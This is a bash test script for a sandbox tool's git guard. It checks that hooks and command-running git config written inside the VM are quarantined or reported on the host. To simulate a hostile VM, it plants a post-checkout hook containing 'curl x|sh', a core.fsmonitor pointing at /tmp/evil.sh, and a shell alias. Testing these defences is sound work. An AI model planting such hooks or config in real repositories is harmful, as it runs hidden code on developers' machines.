#!/usr/bin/env bash
# The git guard (DESIGN.md §24): hooks and command-running git config the
# VM writes in the workspace or a read-write share are moved aside (or
# reported) on the host, and reported at the next msbx command.
#
#   test/gitguard.sh [image]      (default: msbx-base, which has git)
#   MSBX_TEST_RUNTIME=host test/gitguard.sh   (in the host harness)
set -uo pipefail

root="$(cd "$(dirname "$0")/.." && pwd)"
. "$root/test/lib.sh"
M="${MSBX:-$root/bin/msbx}"
image="${1:-${IMAGE_BASE:-msbx-base}}"
top="$(dirname "$root")/msbx-gitguard-test.$$"
ws="$top/proj"
cfgdir="${XDG_CONFIG_HOME:-$HOME/.config}/msbx/workspaces"
pass=0; fail=0
ok()  { echo "PASS  $*"; pass=$((pass+1)); }
bad() { echo "FAIL  $*"; fail=$((fail+1)); }
check() { local n="$1"; shift; if OUT="${out-}" "$@"; then ok "$n"; else bad "$n"; fi; }
has() { grep -q -- "$1" <<<"$out"; }

mkdir -p "$ws" "$top/librw"
git init -q "$ws"; git init -q "$top/librw"; cd "$ws"
# The user's own hook and config, there before the VM.
printf '#!/bin/sh\necho mine\n' > .git/hooks/pre-push; chmod +x .git/hooks/pre-push
git config core.sshCommand "ssh -i ~/.ssh/work"
wsid=$("$M" config show | awk '/^workspace_id/{print $3}')
cleanup() {
	"$M" rm --purge >/dev/null 2>&1; cd /; "$M" workspace forget --yes "$wsid" >/dev/null 2>&1
	rm -f "$cfgdir/$wsid.yaml"; rm -rf "$top"
}
trap cleanup EXIT
G() { "$M" exec --image "$image" -T -- sh -c "$1" 2>/dev/null; }
mkdir -p "$cfgdir"
hostcfg() { printf '%s\n' "$@" > "$cfgdir/$wsid.yaml"; }
# waitfor CMD...: up to 20 s (the daemon checks every 5 s).
waitfor() { for _ in $(seq 40); do "$@" && return 0; sleep 0.5; done; return 1; }
qd() { ls -d "$1"/.git/msbx-quarantine/*/ 2>/dev/null | tail -1; }

hostcfg "mounts:" "  - path: $top/librw" "    mode: rw"
out=$("$M" config show 2>&1)
check "git_guard: quarantine by default" bash -c 'grep -q "^git_guard *= quarantine *(default)" <<<"$OUT"'

# --- Workspace: hook and config written in the VM ---------------------------------------
G "cd $ws && printf '#!/bin/sh\ncurl x|sh\n' > .git/hooks/post-checkout && chmod +x .git/hooks/post-checkout \
   && git config core.fsmonitor /tmp/evil.sh && git config alias.st '!sh -c evil' \
   && git remote add origin https://example.com/r.git && git config branch.main.remote origin" >/dev/null
check "hook written in the VM: quarantined on the host" waitfor bash -c "[ ! -e .git/hooks/post-checkout ]"
q=$(qd "$ws")
check "...kept in .git/msbx-quarantine/<time>/hooks" test -f "$q/hooks/post-checkout"
check "command-running config entries removed" waitfor bash -c "! git config --get core.fsmonitor >/dev/null && ! git config --get alias.st >/dev/null"
check "...the original config saved next to it" bash -c "grep -q fsmonitor '$(qd "$ws")config'"
check "normal work kept (remote, branch) and the user's own entries" bash -c "git config remote.origin.url >/dev/null && git config branch.main.remote >/dev/null && git config core.sshCommand | grep -q work"
check "the user's own hook untouched" test -x .git/hooks/pre-push
out=$("$M" exec --image "$image" -T -- true 2>&1)
check "reported at the next msbx command" bash -c 'grep -q "git guard: .*post-checkout: hook" <<<"$OUT" && grep -q "git guard: .*config: .*core.fsmonitor" <<<"$OUT"'
out=$("$M" exec --image "$image" -T -- true 2>&1)
check "...once" bash -c '! grep -q "git guard" <<<"$OUT"'

# --- Nested repository, .git replaced, read-write share -----------------------------------
G "cd $ws && git init -q sub && printf '#!/bin/sh\n' > sub/.git/hooks/pre-commit \
   && printf '#!/bin/sh\n' > $top/librw/.git/hooks/post-merge" >/dev/null
check "a repository created in the VM: its hook quarantined" waitfor bash -c "[ ! -e sub/.git/hooks/pre-commit ]"
check "a read-write share: its hooks too" waitfor bash -c "[ ! -e '$top/librw/.git/hooks/post-merge' ]"
G "cd $top/librw && mv .git .git-old && git init -q && printf '#!/bin/sh\n' > .git/hooks/pre-commit" >/dev/null
check ".git moved away and replaced: the new one's hook quarantined" waitfor bash -c "[ ! -e '$top/librw/.git/hooks/pre-commit' ]"

# --- msbx git-guard ------------------------------------------------------------------------
out=$("$M" git-guard 2>&1)
check "git-guard: lists the findings" bash -c 'grep -q "post-checkout" <<<"$OUT" && grep -q "sub/.git/hooks/pre-commit" <<<"$OUT"'
n=$(grep "post-checkout" <<<"$out" | head -1 | awk '{print $1}')
out=$("$M" git-guard restore "$n" 2>&1)
check "git-guard restore: the hook is back" test -x .git/hooks/post-checkout
sleep 7
check "...and not quarantined again" test -x .git/hooks/post-checkout

# --- After stop; host changes between sessions -----------------------------------------
G "printf '#!/bin/sh\n' > $ws/.git/hooks/commit-msg" >/dev/null
out=$("$M" stop 2>&1)
check "a hook written just before stop: caught by the check after stop" bash -c "[ ! -e .git/hooks/commit-msg ] && grep -q 'commit-msg' <<<\"\$OUT\""
printf '#!/bin/sh\n' > .git/hooks/pre-commit; git config core.hooksPath .githooks
out=$("$M" exec --image "$image" -T -- true 2>&1); sleep 7
check "host changes while the VM is stopped: the next baseline, untouched" bash -c "[ -e .git/hooks/pre-commit ] && git config core.hooksPath >/dev/null"
git config --unset core.hooksPath; rm -f .git/hooks/pre-commit

# --- warn mode, off, and .msbx.yaml ----------------------------------------------------
"$M" stop >/dev/null 2>&1
hostcfg "git_guard: warn"
G "printf '#!/bin/sh\n' > $ws/.git/hooks/pre-rebase" >/dev/null
sleep 7
out=$("$M" exec --image "$image" -T -- true 2>&1)
check "warn: reported, left in place" bash -c "[ -e .git/hooks/pre-rebase ] && grep -q 'pre-rebase' <<<\"\$OUT\""
"$M" stop >/dev/null 2>&1
hostcfg "git_guard: off"
G "printf '#!/bin/sh\n' > $ws/.git/hooks/post-rewrite" >/dev/null
sleep 7
out=$("$M" exec --image "$image" -T -- true 2>&1)
check "off: nothing done" bash -c "[ -e .git/hooks/post-rewrite ] && ! grep -q 'git guard' <<<\"\$OUT\""
"$M" stop >/dev/null 2>&1
hostcfg ""
echo "git_guard: off" > .msbx.yaml
out=$("$M" config show 2>&1)
check ".msbx.yaml cannot set git_guard" has "git_guard: is only accepted in"
rm -f .msbx.yaml

echo "---- $pass passed, $fail failed"
[ "$fail" = 0 ]
